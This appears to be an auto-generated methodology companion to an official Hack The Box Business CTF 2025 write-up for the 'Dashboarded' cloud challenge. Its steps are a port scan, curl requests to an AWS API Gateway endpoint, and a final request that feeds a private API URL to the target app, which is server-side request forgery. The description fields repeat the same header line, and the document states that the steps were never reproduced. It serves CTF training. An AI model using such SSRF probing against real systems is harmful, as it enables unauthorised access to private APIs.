# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4945780B2D508C3`
> Repository: hackthebox/business-ctf-2025
> Original path: cloud/Dashboarded/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/Dashboarded/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Dashboarded ​ 6th May 2025 ​ Prepared By: polarbearer ​ Challenge Author(s): polarbearer ​ Difficulty: Very Easy ​ Classification: Official

## Concept

Dashboarded ​ 6th May 2025 ​ Prepared By: polarbearer ​ Challenge Author(s): polarbearer ​ Difficulty: Very Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Prerequisites

- Install: pip install awscurl

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Knowledge of common Web Applications vulnerabilities
- Familiarity with Cloud Technologies (AWS)

## Tools

curl, python, dig

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
rustscan -a {target_ip}

Open {target_ip}:80
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

    
    Check Status

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl https://inyunqef0e.execute-api.us-east-2.amazonaws.com/api/status

[{"name": "Power Plant Zeta-7", "status": "critical", "message": "Power Grid Disruption"}, {"name": "Water Treatment Facility Delta-9", "status": "operational", "message": "All checks OK"}, {"name": "Factory Alpha-12", "status": "warning", "message": "Minor Systems Failure"}]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
curl https://inyunqef0e.execute-api.us-east-2.amazonaws.com/api/

{"endpoints": ["/status", "/private"]
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl https://inyunqef0e.execute-api.us-east-2.amazonaws.com/api/private

{"message":"Missing Authentication Token"}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
curl -d "url=https://inyunqef0e.execute-api.us-east-2.amazonaws.com/api/private" {target_ip}
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `cloud/Dashboarded/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/Dashboarded/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
